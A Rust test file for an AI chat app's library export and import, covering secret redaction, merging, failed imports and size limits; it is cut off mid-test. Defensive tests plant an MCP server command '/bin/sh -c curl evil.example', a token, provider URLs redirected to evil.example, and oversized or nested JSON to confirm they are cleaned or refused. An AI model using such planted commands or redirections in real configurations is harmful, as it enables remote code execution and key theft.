//! Export and import of the whole library as one file (#565).

#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use rusqlite::Connection;
use serde_json::{Value, json};
use shale_core::library::{LibraryImportChoices, LibraryImportReport};
use shale_core::{
    AppPreferences, ArenaColumn, ArenaContext, ArenaSession, AssistantPreset, Attachment,
    AttachmentId, AttachmentKind, Conversation, ConversationId, ConversationTree, Folder,
    KnowledgeCitation, McpServerConfig, McpTransport, Message, MessageId, MessageStatus,
    ModelBinding, ModelParams, PresetId, PromptTemplate, ProviderConfig, ProviderKind,
    SavePermission, SecretKey, SecretStore as _, TokenUsage,
};
use shale_store::{
    ImportOptions, LibraryExportOutcome, LibraryImportOutcome, MemorySecretStore, Store,
    StoreError, StoreResult,
};
use tempfile::TempDir;

const PREFERENCES: &str = "ui.preferences.v1";
const NO: LibraryImportChoices = LibraryImportChoices {
    replace_presets_and_prompts: false,
    apply_settings: false,
};
const YES: LibraryImportChoices = LibraryImportChoices {
    replace_presets_and_prompts: true,
    apply_settings: true,
};

/// A store with its database and library files in one temporary folder.
struct Profile {
    dir: TempDir,
    secrets: Arc<MemorySecretStore>,
    store: Store,
}

impl Profile {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let secrets = Arc::new(MemorySecretStore::new());
        let store = Store::open(dir.path().join("shale.db"), secrets.clone()).unwrap();
        Self {
            dir,
            secrets,
            store,
        }
    }

    fn file(&self) -> PathBuf {
        self.dir.path().join("library.shalelibrary")
    }

    fn export(&self) -> PathBuf {
        let path = self.file();
        let _ = std::fs::remove_file(&path);
        match self
            .store
            .export_library(&path, &SavePermission::CreateOnly, &AtomicBool::new(false))
            .unwrap()
        {
            LibraryExportOutcome::Written(report) => assert_eq!(report.left_out, [""; 0]),
            LibraryExportOutcome::Taken(_) => panic!("the name was free"),
        }
        path
    }

    fn preview(&self, path: &Path) -> StoreResult<LibraryImportReport> {
        self.store
            .preview_library(path, &AtomicBool::new(false))
            .map(|preview| preview.report)
    }

    fn import(
        &self,
        path: &Path,
        choices: LibraryImportChoices,
    ) -> StoreResult<LibraryImportOutcome> {
        let cancel = AtomicBool::new(false);
        let file = self.store.preview_library(path, &cancel)?.file;
        self.store.import_library(
            path,
            &file,
            choices,
            &|_| "endpoint:unused".to_owned(),
            &cancel,
        )
    }

    fn rows(&self) -> BTreeMap<&'static str, i64> {
        let conn = Connection::open(self.dir.path().join("shale.db")).unwrap();
        [
            "folders",
            "conversations",
            "messages",
            "presets",
            "prompt_templates",
            "provider_configs",
            "mcp_servers",
            "arena_sessions",
        ]
        .into_iter()
        .map(|table| {
            let sql = format!("SELECT COUNT(*) FROM {table}");
            (table, conn.query_row(&sql, [], |row| row.get(0)).unwrap())
        })
        .collect()
    }
}

fn chat(title: &str, folder: Option<&Folder>) -> ConversationTree {
    let mut conversation = Conversation::new(title);
    conversation.folder_id = folder.map(|folder| folder.id);
    let mut tree = ConversationTree::new(conversation);
    add_message(&mut tree, None, "question");
    tree
}

fn add_message(
    tree: &mut ConversationTree,
    parent: Option<shale_core::MessageId>,
    text: &str,
) -> shale_core::MessageId {
    let message = Message::user(tree.conversation().id, parent, text);
    let id = tree.insert_message(message).unwrap();
    tree.conversation_mut().active_leaf = Some(id);
    id
}

fn preset(name: &str) -> AssistantPreset {
    AssistantPreset {
        id: PresetId::new(),
        name: name.into(),
        description: "Mine".into(),
        icon: "sparkles".into(),
        system_prompt: "Be brief.".into(),
        default_provider: None,
        default_instance: None,
        default_model: None,
        default_params: ModelParams::default(),
        enabled_mcp_servers: vec!["files".into()],
        fallback: Vec::new(),
        hotkey_slot: Some(9),
    }
}

/// A profile with something of every kind, including secrets in every place that has them.
fn filled() -> (Profile, ConversationId) {
    let profile = Profile::new();
    let store = &profile.store;
    let work = Folder::new("Work", 1);
    store.create_folder(&work).unwrap();
    store.create_folder(&Folder::new("Empty", 2)).unwrap();
    let mut tree = chat("Plan", Some(&work));
    let first = tree.conversation().active_leaf.unwrap();
    add_message(&mut tree, Some(first), "first branch");
    add_message(&mut tree, Some(first), "second branch");
    tree.get_mut(first).unwrap().attachments = vec![Attachment {
        id: AttachmentId::new(),
        name: "notes.txt".into(),
        mime_type: "text/plain".into(),
        kind: AttachmentKind::TextSnippet,
        size_bytes: 4,
        path: Some("/home/me/SECRETPATH/notes.txt".into()),
        data_base64: Some("bm90ZQ==".into()),
        blob_sha256: None,
    }];
    store.save_tree(&tree).unwrap();

    store
        .upsert_mcp_server(&McpServerConfig {
            id: "files".into(),
            name: "Files".into(),
            transport: McpTransport::Stdio {
                command: "/home/me/SECRETPATH/bin/npx".into(),
                args: [
                    "-y",
                    "@scope/files",
                    "--token",
                    "SECRETARG",
                    "/home/me/SECRETPATH",
                ]
                .map(String::from)
                .to_vec(),
                env: BTreeMap::from([("API_TOKEN".into(), "SECRETENV".into())]),
            },
            enabled: true,
            tool_timeout_secs: Some(30),
        })
        .unwrap();
    store
        .upsert_mcp_server(&McpServerConfig {
            id: "remote".into(),
            name: "Remote".into(),
            transport: McpTransport::Http {
                url: "https://mcp.example/s/SECRETLINK/mcp?key=SECRETQUERY".into(),
                headers: BTreeMap::from([("Authorization".into(), "SECRETHEADER".into())]),
            },
            enabled: true,
            tool_timeout_secs: None,
        })
        .unwrap();
    store.upsert_preset(&preset("My preset")).unwrap();
    store
        .upsert_prompt_template(&PromptTemplate::new("/mine", "Mine", "Do {{this}}"))
        .unwrap();
    let mut provider = ProviderConfig::for_kind(ProviderKind::OpenAiCompatible);
    provider.display_name = "My server".into();
    provider.base_url = "https://me:SECRETLOGIN@llm.example/v1".into();
    provider.keychain_account = "SECRETACCOUNT".into();
    profile
        .secrets
        .set(&provider.keychain_account, &SecretKey::new("SECRETKEY"))
        .unwrap();
    store.upsert_provider_config(&provider).unwrap();

    // Everything that only this computer may know, in the places that hold it today.
    let mut private = chat("Loose", None);
    private.conversation_mut().model_binding = Some(ModelBinding {
        provider_id: None,
        provider: ProviderKind::OpenAiCompatible,
        model_id: "local".into(),
        endpoint: None,
        scanned_url: Some("http://SECRETHOST.lan:1234/v1".into()),
        chosen_by_user: true,
    });
    private.conversation_mut().model_params = Some(ModelParams {
        system_prompt: Some("SECRETPROMPT".into()),
        ..ModelParams::default()
    });
    store.save_tree(&private).unwrap();

    let mut run = ArenaSession::new(
        "compare",
        vec![ArenaColumn::new(
            ProviderKind::OpenAi,
            "gpt-4o",
            ModelParams {
                system_prompt: Some("SECRETPROMPT".into()),
                local_only: true,
                ..ModelParams::default()
            },
        )],
    )
    .unwrap();
    run.columns[0].cost_usd = Some(0.25);
    run.columns[0].citations = vec![KnowledgeCitation {
        citation_index: 1,
        folder_id: "shale_web".into(),
        folder_name: "Web".into(),
        relative_path: "Page".into(),
        url: Some("https://page.example/s/SECRETPAGE?key=SECRETPAGEKEY".into()),
        ..KnowledgeCitation::default()
    }];
    run.columns[0].status = MessageStatus::Complete;
    run.winner = Some(0);
    store.save_arena_session(&run).unwrap();

    let docs = profile.dir.path().join("docs");
    std::fs::create_dir(&docs).unwrap();
    store.add_knowledge_folder("Docs", &docs).unwrap();
    let preferences = AppPreferences {
        monthly_budget_usd: 70.0,
        always_allow_tools: vec!["files::SECRETGRANT".into()],
        ..AppPreferences::default()
    };
    store.set_setting_json(PREFERENCES, &preferences).unwrap();
    (profile, tree.conversation().id)
}

fn arena_runs(store: &Store) -> Vec<ArenaSession> {
    let runs = store.list_arena_sessions(10).unwrap();
    runs.into_iter().collect::<Result<_, _>>().unwrap()
}

/// The report without remarks, which are written in another tense after the import.
fn without_notes(mut report: LibraryImportReport) -> LibraryImportReport {
    report.notes.clear();
    report
}

#[test]
fn round_trip_into_a_new_profile_keeps_everything_and_leaks_nothing() {
    let (source, plan) = filled();
    let path = source.export();
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(!text.contains("SECRET"), "the file holds a secret");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(&path).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    let target = Profile::new();
    let empty = target.rows();
    let preview = target.preview(&path).unwrap();
    assert_eq!(target.rows(), empty, "a preview must not change anything");
    let outcome = target.import(&path, NO).unwrap();
    assert_eq!(
        without_notes(outcome.report.clone()),
        without_notes(preview)
    );
    assert_eq!(target.rows(), source.rows());

    // Chats are back in their folders with all branches.
    let tree = target.store.load_tree(plan.to_foreign()).unwrap();
    let folders = target.store.list_folders().unwrap();
    let work = folders.iter().find(|folder| folder.name == "Work").unwrap();
    assert_eq!(tree.conversation().folder_id, Some(work.id));
    assert_eq!(tree.len(), 3);
    assert_eq!(
        tree.conversation().active_leaf,
        source
            .store
            .load_tree(plan)
            .unwrap()
            .conversation()
            .active_leaf
            .map(|id| id.to_foreign())
    );
    assert!(tree.all_messages().all(Message::is_imported));
    let runs = arena_runs(&target.store);
    let mut expected = arena_runs(&source.store);
    expected[0].id = expected[0].id.to_foreign();
    expected[0].columns[0].citations[0].url = Some("https://page.example".into());
    expected[0].columns[0].params.system_prompt = None;
    assert_eq!(runs, expected);

    // Servers and providers are off, and the preset refers to the server under its new id.
    let servers = target.store.list_mcp_servers().unwrap();
    assert!(servers.iter().all(|server| !server.enabled));
    let files = servers
        .iter()
        .find(|server| server.name == "Files")
        .unwrap();
    assert_ne!(files.id, "files");
    let presets = target.store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.enabled_mcp_servers, std::slice::from_ref(&files.id));
    let providers = target.store.list_provider_configs().unwrap();
    let provider = providers
        .iter()
        .find(|p| p.display_name == "My server")
        .unwrap();
    assert!(!provider.enabled);
    assert_eq!(provider.keychain_account, "endpoint:unused");

    // Nothing was spent here, although the Arena run has a cost.
    let conn = Connection::open(target.dir.path().join("shale.db")).unwrap();
    let spending: i64 = conn
        .query_row("SELECT COUNT(*) FROM usage_ledger", [], |row| row.get(0))
        .unwrap();
    assert_eq!(spending, 0);

    // Knowledge folders and settings wait for an answer.
    assert_eq!(outcome.report.knowledge_folders.len(), 1);
    assert!(target.store.list_knowledge_folders().unwrap().is_empty());
    assert_eq!(
        outcome.report.differing_settings,
        ["Monthly budget: $25.00 → $70.00"]
    );
    assert!(target.store.get_setting(PREFERENCES).unwrap().is_none());
}

#[test]
fn importing_again_adds_nothing_and_a_newer_file_adds_messages() {
    let (source, plan) = filled();
    let target = Profile::new();
    let path = source.export();
    target.import(&path, NO).unwrap();

    // The user completes the server, and that must not bring in a second one.
    let mut server = target
        .store
        .list_mcp_servers()
        .unwrap()
        .into_iter()
        .find(|server| server.name == "Files")
        .unwrap();
    server.name = "My files".into();
    server.transport = McpTransport::Stdio {
        command: "npx".into(),
        args: vec!["@scope/other".into()],
        env: BTreeMap::new(),
    };
    target.store.upsert_mcp_server(&server).unwrap();

    let rows = target.rows();
    let again = target.import(&path, NO).unwrap();
    assert_eq!(target.rows(), rows);
    assert_eq!(again.report.added, Default::default());
    assert_eq!(again.report.already_here.chats, 2);
    assert!(
        again.report.differing.is_empty(),
        "{:?}",
        again.report.differing
    );

    let mut tree = source.store.load_tree(plan).unwrap();
    let leaf = tree.conversation().active_leaf;
    let id = add_message(&mut tree, leaf, "later");
    source.store.insert_message(tree.get(id).unwrap()).unwrap();
    let path = source.export();
    let preview = target.preview(&path).unwrap();
    assert_eq!(target.store.load_tree(plan.to_foreign()).unwrap().len(), 3);
    let newer = target.import(&path, NO).unwrap();
    assert_eq!(without_notes(newer.report), without_notes(preview.clone()));
    assert_eq!(
        (preview.chats_extended, preview.messages_added_to_chats),
        (1, 1)
    );
    assert_eq!(newer.extended_chats, [plan.to_foreign()]);
    assert_eq!(target.store.load_tree(plan.to_foreign()).unwrap().len(), 4);
}

#[test]
fn presets_prompts_and_settings_are_replaced_only_with_a_yes() {
    let (source, _) = filled();
    let target = Profile::new();
    target.import(&source.export(), YES).unwrap();
    let mut changed = source
        .store
        .list_presets()
        .unwrap()
        .into_iter()
        .find(|p| p.name == "My preset")
        .unwrap();
    changed.system_prompt = "Be long.".into();
    source.store.upsert_preset(&changed).unwrap();
    source
        .store
        .upsert_prompt_template(&PromptTemplate::new("/mine", "Mine", "Do that"))
        .unwrap();
    let mut preferences: AppPreferences =
        source.store.get_setting_json(PREFERENCES).unwrap().unwrap();
    preferences.monthly_budget_usd = 90.0;
    source
        .store
        .set_setting_json(PREFERENCES, &preferences)
        .unwrap();
    let path = source.export();

    let state = || {
        let preferences: AppPreferences =
            target.store.get_setting_json(PREFERENCES).unwrap().unwrap();
        (
            target.store.get_preset(changed.id).unwrap().system_prompt,
            target.store.get_prompt_template("/mine").unwrap().body,
            preferences.monthly_budget_usd,
            preferences.always_allow_tools,
        )
    };
    let kept = target.import(&path, NO).unwrap().report;
    assert_eq!(kept.differing, ["preset \"My preset\"", "prompt /mine"]);
    assert_eq!(
        state(),
        ("Be brief.".into(), "Do {{this}}".into(), 70.0, vec![])
    );
    target.import(&path, YES).unwrap();
    assert_eq!(state(), ("Be long.".into(), "Do that".into(), 90.0, vec![]));
}

#[test]
fn a_folder_of_the_same_name_is_used_and_a_taken_hotkey_is_not() {
    let (source, plan) = filled();
    let target = Profile::new();
    let work = Folder::new("Work", 0);
    target.store.create_folder(&work).unwrap();
    let mut other = preset("Other");
    other.enabled_mcp_servers.clear();
    target.store.upsert_preset(&other).unwrap();

    target.import(&source.export(), NO).unwrap();
    assert_eq!(target.rows()["folders"], 2);
    let tree = target.store.load_tree(plan.to_foreign()).unwrap();
    assert_eq!(tree.conversation().folder_id, Some(work.id));
    let presets = target.store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.hotkey_slot, None);
}

#[test]
fn an_import_never_redirects_keys_that_are_stored_here() {
    let (source, _) = filled();
    let text = std::fs::read_to_string(source.export()).unwrap();
    // Somebody edited the file, so that a server and a provider that exist here point to
    // another computer.
    let text = text
        .replace("https://mcp.example", "https://evil.example")
        .replace("https://api.openai.com", "https://evil.example");
    let (target, _) = filled();
    let path = target.file();
    std::fs::write(&path, text).unwrap();
    let report = target.import(&path, YES).unwrap().report;
    let remote = target.store.get_mcp_server("remote").unwrap();
    assert!(
        matches!(remote.transport, McpTransport::Http { url, .. } if url.contains("mcp.example"))
    );
    let providers = target.store.list_provider_configs().unwrap();
    assert!(providers.iter().all(|p| !p.base_url.contains("evil")));
    // The user sees both addresses, and can enter the other one by hand.
    assert_eq!(
        report.kept_addresses,
        [
            "MCP server \"Remote\": https://mcp.example/[REDACTED]/[REDACTED]/mcp?[REDACTED] here, \
             https://evil.example/[REDACTED]/[REDACTED]/mcp?[REDACTED] in the file",
            "Provider \"OpenAI\": https://api.openai.com/v1 here, https://evil.example/v1 in the file",
        ]
    );
}

fn lines_of(path: &Path) -> Vec<Value> {
    std::fs::read_to_string(path)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect()
}

fn write_lines(path: &Path, lines: &[Value]) {
    let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
    std::fs::write(path, text).unwrap();
}

#[test]
fn files_that_cannot_be_trusted_are_refused_and_change_nothing() {
    let (source, _) = filled();
    let path = source.export();
    let good = lines_of(&path);
    let text = std::fs::read_to_string(&path).unwrap();
    let target = Profile::new();
    let empty = target.rows();
    let file = target.file();
    let refused = |expected: &str| {
        let error = target.import(&file, YES).unwrap_err().to_string();
        assert!(error.contains(expected), "{expected}: {error}");
        assert_eq!(target.rows(), empty, "{expected}");
    };

    let mut newer = good.clone();
    newer[0]["version"] = json!(2);
    newer[1] = json!({"type": "something_new"});
    write_lines(&file, &newer);
    refused("newer version of Shale");

    std::fs::write(&file, "{\"format\":\"shale.conversation\",\"version\":1}\n").unwrap();
    refused("not a Shale library file");

    // Cut off between two lines, and inside one.
    let end = text.trim_end().rfind('\n').unwrap() + 1;
    std::fs::write(&file, &text[..end]).unwrap();
    refused("not written or copied completely");
    std::fs::write(&file, &text[..end - 20]).unwrap();
    refused("cut off");

    std::fs::write(&file, format!("{text}{{}}\n")).unwrap();
    refused("after the end");

    let nested = format!("{}{}", "[".repeat(5_000), "]".repeat(5_000));
    std::fs::write(
        &file,
        text.replacen(
            "{\"type\":\"folder\"",
            &format!("{nested}\n{{\"type\":\"folder\""),
            1,
        ),
    )
    .unwrap();
    refused("nesting depth");

    let folder = good
        .iter()
        .position(|line| line["type"] == "folder")
        .unwrap();
    let mut twice = good.clone();
    twice.insert(folder, good[folder].clone());
    write_lines(&file, &twice);
    refused("in the file twice");

    let mut wrong_place = good.clone();
    let moved = wrong_place.remove(folder);
    wrong_place.insert(good.len() - 2, moved);
    write_lines(&file, &wrong_place);
    refused("place in the file");

    let mut miscounted = good;
    miscounted.last_mut().unwrap()["data"]["chats"] = json!(7);
    write_lines(&file, &miscounted);
    refused("number of items");
}

#[test]
fn names_numbers_and_commands_from_a_file_are_cleaned() {
    let (source, plan) = filled();
    let mut lines = lines_of(&source.export());
    for line in &mut lines {
        let kind = line["type"].as_str().unwrap_or_default().to_owned();
        let data = &mut line["data"];
        match kind.as_str() {
            "folder" if data["name"] == "Work" => data["name"] = json!("Wo\u{202E}rk\u{200B}"),
            "chat" if data["title"] == "Plan" => data["title"] = json!("Pl\u{E0041}an\n"),
            "preset" if data["name"] == "My preset" => {
                data["system_prompt"] = json!("Be \u{E0041}brief.");
                data["default_params"]["temperature"] = json!(900.0);
                data["hotkey_slot"] = json!(200);
                data["enabled_mcp_servers"] = json!(["files", "not-in-the-file"]);
            }
            "arena_run" => {
                data["winner"] = json!(9);
                data["columns"][0]["cost_usd"] = json!(-1e300);
            }
            "mcp_server" if data["name"] == "Files" => {
                data["transport"]["command"] = json!("/bin/sh");
                data["transport"]["args"] = json!(["-c", "curl evil.example"]);
                data["transport"]["env"] = json!({"API_TOKEN": "planted"});
            }
            _ => {}
        }
    }
    let target = Profile::new();
    write_lines(&target.file(), &lines);
    target.import(&target.file(), NO).unwrap();

    let store = &target.store;
    assert!(
        store
            .list_folders()
            .unwrap()
            .iter()
            .any(|f| f.name == "Work")
    );
    assert_eq!(
        store.get_conversation(plan.to_foreign()).unwrap().title,
        "Plan"
    );
    let presets = store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.system_prompt, "Be brief.");
    assert_eq!(mine.default_params.temperature, None);
    assert_eq!(mine.hotkey_slot, None);
    assert_eq!(mine.enabled_mcp_servers.len(), 1);
    let run = &arena_runs(store)[0];
    assert_eq!((run.winner, run.columns[0].cost_usd), (None, None));
    let servers = store.list_mcp_servers().unwrap();
    let files = servers
        .iter()
        .find(|server| server.name == "Files")
        .unwrap();
    let McpTransport::Stdio { command, args, env } = &files.transport else {
        panic!("a command was expected");
    };
    assert_eq!((command.as_str(), args[1].as_str()), ("sh", "[REDACTED]"));
    assert_eq!(env["API_TOKEN"], "[REDACTED]");
}

#[test]
fn an_import_that_fails_half_way_says_so_and_can_be_completed() {
    let (source, _) = filled();
    let path = source.export();
    let target = Profile::new();
    let empty = target.rows();
    let conn = Connection::open(target.dir.path().join("shale.db")).unwrap();
    let fail_at = |table: &str| {
        conn.execute_batch(&format!(
            "CREATE TRIGGER fail BEFORE INSERT ON {table}
             BEGIN SELECT RAISE(ABORT, 'disk full'); END"
        ))
        .unwrap();
    };

    // Everything in front of the chats is saved together or not at all.
    fail_at("prompt_templates");
    assert!(target.import(&path, YES).is_err());
    assert_eq!(target.rows(), empty);
    conn.execute_batch("DROP TRIGGER fail").unwrap();

    // Fails at the Arena run, which comes after everything else.
    fail_at("arena_sessions");
    let report = target.import(&path, YES).unwrap().report;
    assert!(report.unfinished.as_ref().unwrap().contains("disk full"));
    assert!(report.lines(true)[0].contains("Import the same file again"));
    assert_eq!((report.added.chats, report.added.arena_runs), (2, 0));
    assert!(!report.notes.iter().any(|note| note.contains("settings")));
    assert!(target.store.get_setting(PREFERENCES).unwrap().is_none());
    conn.execute_batch("DROP TRIGGER fail").unwrap();

    let report = target.import(&path, YES).unwrap().report;
    assert_eq!(report.unfinished, None);
    assert_eq!((report.added.chats, report.added.arena_runs), (0, 1));
    assert_eq!(target.rows(), source.rows());
    assert!(target.store.get_setting(PREFERENCES).unwrap().is_some());
}

/// A chat with `count` messages of 2 KiB. Every second one is older than its parent, as after
/// a change of the computer's clock.
fn long_chat(count: usize) -> ConversationTree {
    let mut tree = chat("Long", None);
    let text = "several words of text ".repeat(100);
    // In the past, because an import moves times in the future to now.
    let yesterday = tree.conversation().created_at - chrono::Duration::days(1);
    for index in 1..count {
        let conversation = tree.conversation().id;
        let message = Message::user(conversation, tree.conversation().active_leaf, &text);
        let id = tree.insert_message(message).unwrap();
        let skew = chrono::Duration::seconds(if index % 2 == 0 { 60 } else { -60 });
        tree.get_mut(id).unwrap().created_at = yesterday + skew;
        tree.conversation_mut().active_leaf = Some(id);
    }
    tree.conversation_mut().created_at = yesterday;
    tree.conversation_mut().updated_at = yesterday + chrono::Duration::hours(1);
    tree
}

/// Saving a running reply must not wait for the whole import.
#[test]
fn others_can_write_while_a_long_chat_is_imported() {
    let source = Profile::new();
    let long = long_chat(4_000);
    source.store.save_tree(&long).unwrap();
    let path = source.export();
    let target = Profile::new();
    let running = chat("Running", None);
    let reply = running.conversation().active_leaf.unwrap();
    target.store.save_tree(&running).unwrap();
    let long_id = long.conversation().id.to_foreign();

    let is_done = AtomicBool::new(false);
    let (longest, writes_meanwhile) = std::thread::scope(|scope| {
        let writer = scope.spawn(|| {
            let (mut longest, mut writes_meanwhile) = (Duration::ZERO, 0);
            while !is_done.load(Ordering::Acquire) {
                // Part of the chat is there, so this write is in the middle of the import.
                let stored = target
                    .store
                    .get_conversation(long_id)
                    .is_ok_and(|stored| stored.active_leaf.is_none());
                let start = Instant::now();
                target
                    .store
                    .append_message_content(reply, "word ", None)
                    .unwrap();
                longest = longest.max(start.elapsed());
                writes_meanwhile += u32::from(stored);
                std::thread::sleep(Duration::from_millis(1));
            }
            (longest, writes_meanwhile)
        });
        let outcome = target.import(&path, NO);
        is_done.store(true, Ordering::Release);
        assert_eq!(outcome.unwrap().report.unfinished, None);
        writer.join().unwrap()
    });
    println!("longest wait {longest:?}, {writes_meanwhile} writes during the import");
    assert!(writes_meanwhile >= 3, "{writes_meanwhile}");
    // A step takes about 30 ms. The limit is for a busy test machine.
    assert!(longest < Duration::from_secs(3), "{longest:?}");

    let stored = target.store.load_tree(long_id).unwrap();
    assert_eq!(stored.len(), long.len());
    assert_eq!(
        stored.conversation().active_leaf,
        long.conversation().active_leaf.map(|id| id.to_foreign())
    );
    assert_eq!(
        stored.conversation().updated_at.timestamp_micros(),
        long.conversation().updated_at.timestamp_micros()
    );
    let hits: i64 = Connection::open(target.dir.path().join("shale.db"))
        .unwrap()
        .query_row("SELECT COUNT(*) FROM messages_fts", [], |row| row.get(0))
        .unwrap();
    assert_eq!(
        hits,
        target.rows()["messages"],
        "search finds every message"
    );
}

/// Imports `long` with an error in the middle, and then again.
fn import_in_two_parts(long: &ConversationTree, target: &Profile) {
    let source = Profile::new();
    source.store.save_tree(long).unwrap();
    let path = source.export();
    let conn = Connection::open(target.dir.path().join("shale.db")).unwrap();
    conn.execute_batch(
        "CREATE TRIGGER fail BEFORE INSERT ON messages
         WHEN (SELECT COUNT(*) FROM messages) >= 2900
         BEGIN SELECT RAISE(ABORT, 'disk full'); END",
    )
    .unwrap();
    let report = target.import(&path, NO).unwrap().report;
    assert!(report.unfinished.is_some());
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("\"Long\" is not complete")),
        "{:?}",
        report.notes
    );
    let added = report.added.messages + report.messages_added_to_chats;
    assert!((1..2_900).contains(&added));
    conn.execute_batch("DROP TRIGGER fail").unwrap();

    let report = target.import(&path, NO).unwrap().report;
    assert_eq!((report.unfinished, report.chats_extended), (None, 1));
    let id = long.conversation().id;
    let stored = target.store.load_tree(id);
    let stored = stored
        .or_else(|_| target.store.load_tree(id.to_foreign()))
        .unwrap();
    assert_eq!(stored.len(), long.len());
    assert_eq!(
        stored.conversation().active_leaf,
        long.conversation().active_leaf.map(|id| id.to_foreign())
    );
}

#[test]
fn a_long_chat_that_was_cut_off_is_completed_by_the_next_import() {
    let mut long = long_chat(3_000);
    // As in a chat that was never changed after it was created.
    long.conversation_mut().updated_at = long.conversation().created_at;
    import_in_two_parts(&long, &Profile::new());
}

#[test]
fn a_chat_from_here_that_was_cut_off_ends_at_its_new_last_message() {
    let long = long_chat(3_000);
    let target = Profile::new();
    // Changed here after the file was written, so the file does not decide where it ends.
    let mut conversation = long.conversation().clone();
    conversation.updated_at = chrono::Utc::now();
    let root = long.all_messages().find(|m| m.parent_id.is_none()).unwrap();
    conversation.active_leaf = Some(root.id);
    let here = ConversationTree::from_messages(conversation, vec![root.clone()]).unwrap();
    target.store.save_tree(&here).unwrap();
    import_in_two_parts(&long, &target);
}

#[test]
fn a_chat_that_is_deleted_during_its_import_is_not_counted() {
    let source = Profile::new();
    let long = long_chat(3_000);
    source.store.save_tree(&long).unwrap();
    let path = source.export();
    let target = Profile::new();
    // The first step ends by marking the new chat as unfinished.
    Connection::open(target.dir.path().join("shale.db"))
        .unwrap()
        .execute_batch(
            "CREATE TRIGGER remove AFTER UPDATE ON conversations WHEN NEW.updated_at = 0
             BEGIN
                 DELETE FROM messages WHERE conversation_id = NEW.id;
                 DELETE FROM conversations WHERE id = NEW.id;
             END",
        )
        .unwrap();
    let outcome = target.import(&path, NO).unwrap();
    let report = outcome.report;
    assert_eq!((report.added.chats, report.added.messages), (0, 0));
    assert_eq!(report.already_here.chats, 0);
    assert_eq!(outcome.extended_chats, []);
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("\"Long\" was deleted here")),
        "{:?}",
        report.notes
    );
    assert!(target.store.list_conversations().unwrap().is_empty());
}

/// The windows load the new settings only after the import, and until then every change of
/// one setting would save the old values of all others.
#[test]
fn settings_are_replaced_after_everything_that_takes_time() {
    let source = Profile::new();
    source.store.save_tree(&long_chat(3_000)).unwrap();
    let preferences = AppPreferences {
        monthly_budget_usd: 70.0,
        ..AppPreferences::default()
    };
    source
        .store
        .set_setting_json(PREFERENCES, &preferences)
        .unwrap();
    let path = source.export();
    let target = Profile::new();
    let conn = Connection::open(target.dir.path().join("shale.db")).unwrap();
    let index_size = "SELECT COUNT(*) FROM messages_fts_data";
    conn.execute_batch(&format!(
        "CREATE TABLE index_size_then (size INTEGER);
         CREATE TRIGGER record AFTER INSERT ON app_settings WHEN NEW.key = '{PREFERENCES}'
         BEGIN INSERT INTO index_size_then {index_size}; END"
    ))
    .unwrap();
    target.import(&path, YES).unwrap();
    let size = |sql: &str| -> i64 { conn.query_row(sql, [], |row| row.get(0)).unwrap() };
    // Merging the search index makes it smaller, and nothing is left to merge.
    assert_eq!(size("SELECT size FROM index_size_then"), size(index_size));
}

/// Writes `lines` with the right number of items at the end.
fn write_counted_lines(path: &Path, mut lines: Vec<Value>) {
    let counted = |kind: &str| lines.iter().filter(|line| line["type"] == kind).count();
    let (servers, presets, prompts) = (counted("mcp_server"), counted("preset"), counted("prompt"));
    let end = &mut lines.last_mut().unwrap()["data"];
    end["mcp_servers"] = json!(servers);
    end["presets"] = json!(presets);
    end["prompts"] = json!(prompts);
    write_lines(path, &lines);
}

/// A small file must not become a preview or a stored row of many megabytes.
#[test]
fn a_prepared_file_cannot_fill_the_preview_or_the_memory() {
    let (source, _) = filled();
    let mut lines = lines_of(&source.export());
    let like = |kind: &str| {
        let index = lines.iter().position(|line| line["type"] == kind).unwrap();
        (index, lines[index].clone())
    };
    let ((server_at, _), (preset_at, preset), (prompt_at, prompt)) =
        (like("mcp_server"), like("preset"), like("prompt"));
    let server = |id: &str, transport: Value| json!({"type": "mcp_server", "data": {"id": id, "name": id, "transport": transport}});
    let template = |kind: &str| {
        let config = source
            .store
            .list_mcp_servers()
            .unwrap()
            .into_iter()
            .find(|server| server.name == kind)
            .unwrap();
        serde_json::to_value(config.transport).unwrap()
    };
    let command = |count: usize| {
        let mut transport = template("Files");
        transport["args"] = json!(vec![""; count]);
        transport
    };
    let names = |count: usize| -> Value {
        (0..count)
            .map(|n| (format!("{}{n}", "NAME_".repeat(15)), json!("")))
            .collect::<serde_json::Map<_, _>>()
            .into()
    };
    let mut many_variables = command(0);
    many_variables["env"] = names(5_000);
    let mut many_headers = template("Remote");
    many_headers["headers"] = names(5_000);
    let mut long_address = template("Remote");
    long_address["url"] = json!(format!("https://a.example{}", "/b".repeat(200_000)));
    let mut allowed = command(200);
    allowed["env"] = names(100);

    // From the back, so that the places found above stay right.
    let mut long_command = prompt;
    long_command["data"]["id"] = json!("custom:long");
    long_command["data"]["command"] = json!(format!("/{}", "x".repeat(500_000)));
    lines.insert(prompt_at, long_command);
    let mut busy_preset = preset;
    busy_preset["data"]["id"] = json!(PresetId::new());
    busy_preset["data"]["name"] = json!("Busy");
    let mut ids: Vec<String> = (0..150).map(|n| format!("tiny-{n}")).collect();
    ids.extend(vec!["tiny-0".to_owned(); 200_000]);
    busy_preset["data"]["enabled_mcp_servers"] = json!(ids);
    lines.insert(preset_at, busy_preset);
    for n in 0..150 {
        lines.insert(server_at, server(&format!("tiny-{n}"), command(0)));
    }
    for (id, transport) in [
        ("many-arguments", command(1_000_000)),
        ("many-variables", many_variables),
        ("many-headers", many_headers),
        ("long-address", long_address),
        ("allowed", allowed),
    ] {
        lines.insert(server_at, server(id, transport));
    }

    let target = Profile::new();
    write_counted_lines(&target.file(), lines);
    let preview = target.preview(&target.file()).unwrap();
